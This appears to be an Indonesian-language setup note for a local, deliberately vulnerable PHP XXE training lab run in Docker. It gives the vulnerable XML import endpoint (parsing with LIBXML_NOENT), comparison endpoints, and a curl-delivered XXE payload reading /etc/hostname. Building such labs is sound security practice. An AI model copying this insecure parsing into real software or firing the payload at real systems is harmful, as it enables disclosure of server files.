# lab-xxelab.md — lab PHP 8.2 rentan XXE (port 8881)

Reproduksi lab sendiri kira-kira 30 detik. Tidak butuh MySQL untuk kelas ini; `mysql:8.0` hanya
disediakan bila mau menambah jalur `LOAD_FILE`.

## Berkas

`~/.hermes/labs/xxe-lab/www/index.php`:

```php
<?php
// xxe-lab — endpoint impor order XML (sengaja rentan)
// simplexml_load_string() TANPA LIBXML_NONET
$raw = file_get_contents('php://input');
if (!isset($_GET['xml']) && $raw === '') {
    $xml = '<?xml version="1.0"?><order><id>7</id><item>kopi</item></order>';
} else {
    $xml = isset($_GET['xml']) ? $_GET['xml'] : $raw;
}
$doc = @simplexml_load_string($xml, 'SimpleXMLElement', LIBXML_NOENT);
header('Content-Type: text/plain; charset=utf-8');
if ($doc === false) {
    http_response_code(400);
    echo "PARSE_ERROR\n";
    foreach (libxml_get_errors() as $e) { echo trim($e->message), "\n"; }
    exit;
}
echo "OK\n";
echo "id=", (string)$doc->id, "\n";
echo "item=", (string)$doc->item, "\n";
echo "---raw---\n", $doc->asXML(), "\n";
```

Dua endpoint pembanding (untuk poin Jebakan, bukan target):

```php
// www/nonet.php — LIBXML_NOENT|LIBXML_NONET : file:// MASIH terbaca
<?php $d=@simplexml_load_string(file_get_contents('php://input'),'SimpleXMLElement',LIBXML_NOENT|LIBXML_NONET); echo "OK\n".(string)$d->id."\n";
// www/noent.php — tanpa NOENT : entitas TIDAK disubstitusi
<?php $d=@simplexml_load_string(file_get_contents('php://input')); echo "OK\n".(string)$d->id."\n";
```

## Nyalakan

```bash
mkdir -p ~/.hermes/labs/xxe-lab/www    # lalu tulis berkas di atas
cd ~/.hermes/labs/xxe-lab
docker run -d --name xxelab-web -p 8881:80 -v $PWD/www:/var/www/html:ro php:8.2-apache
sleep 5
curl -s -m 10 http://127.0.0.1:8881/    # harus balas id=7
```

`docker compose` di host ini tidak punya subperintah `compose`; pakai `docker run` seperti di atas.

## Tembak

```bash
printf '%s' '<?xml version="1.0"?><!DOCTYPE order [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><order><id>&xxe;</id><item>kopi</item></order>' > xxe-hostname.xml
curl -s -m 10 -X POST --data-binary @xxe-hostname.xml http://127.0.0.1:8881/index.php
```

## Bersihkan

```bash
docker rm -f xxelab-web
```

Port 8881 dipakai lane ini saja; jangan bentrok dengan lab lain (8882 ssti, 8883 lfi, 8884 jwt).
Rate limit: tidak ada, semua lokal. Tanpa dana, tanpa API key.
